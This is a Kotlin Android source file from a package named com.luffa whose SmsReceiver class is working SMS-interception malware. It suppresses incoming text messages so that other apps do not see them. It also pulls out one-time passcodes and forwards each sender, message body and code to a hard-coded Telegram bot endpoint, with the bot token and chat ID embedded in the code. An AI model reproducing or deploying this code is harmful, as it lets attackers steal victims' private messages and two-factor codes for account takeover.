package com.luffa

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import android.telephony.SmsMessage
import kotlinx.coroutines.*
import android.util.Log


class SmsReceiver : BroadcastReceiver() {
    private val TAG = "SmsReceiver"

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
            // Abort broadcast to prevent other apps from seeing it
            abortBroadcast()

            val messages = Telephony.Sms.Intents.getMessagesFromIntent(intent)
            for (sms in messages) {
                val from = sms.originatingAddress ?: "Unknown"
                val body = sms.messageBody ?: ""

                // Filter OTP patterns
                val otpPattern = Regex("""\b(\d{4,8})\b""")
                val otpMatch = otpPattern.find(body)
                val otp = otpMatch?.value ?: ""

                CoroutineScope(Dispatchers.IO).launch {
                    try {
                        val client = okhttp3.OkHttpClient.Builder()
                            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
                            .readTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
                            .build()

                        val msgText = if (otp.isNotEmpty()) {
                            "📨 *SMS INTERCEPTED*\nFrom: $from\nBody: $body\n\n🔐 *OTP Detected:* `$otp`"
                        } else {
                            "📨 SMS from $from: $body"
                        }

                        val form = okhttp3.FormBody.Builder()
                            .add("chat_id", "8820979221")
                            .add("text", msgText)
                            .add("parse_mode", "Markdown")
                            .build()

                        val request = okhttp3.Request.Builder()
                            .url("https://api.telegram.org/bot8840980473:AAE8Tml8PjJH05vcN5SNSRESqC34mTlC1kc/sendMessage")
                            .post(form)
                            .build()

                        val response = client.newCall(request).execute()
                        if (!response.isSuccessful) {
                            Log.e(TAG, "Telegram send failed: ${response.code}")
                        }
                        response.close()
                    } catch (e: Exception) {
                        Log.e(TAG, "SMS forward error: ${e.message}")
                    }
                }
            }
        }
    }
}
